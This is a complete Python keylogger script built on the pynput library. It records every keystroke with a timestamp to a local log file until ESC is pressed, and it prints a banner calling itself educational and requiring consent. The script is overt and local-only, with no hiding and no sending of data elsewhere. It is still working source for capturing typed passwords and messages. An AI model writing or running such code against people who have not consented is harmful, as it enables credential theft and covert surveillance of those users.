from pynput import keyboard
from datetime import datetime

log_file = "key_log.txt"

def on_press(key):
    with open(log_file, "a") as f:
        time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            f.write(f"{time} - {key.char}\n")
        except AttributeError:
            f.write(f"{time} - {key}\n")

def on_release(key):
    if key == keyboard.Key.esc:
        print("Keylogger stopped.")
        return False

print("Simple Keylogger Started (Press ESC to stop)")
print("Educational purpose only. User consent required.")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
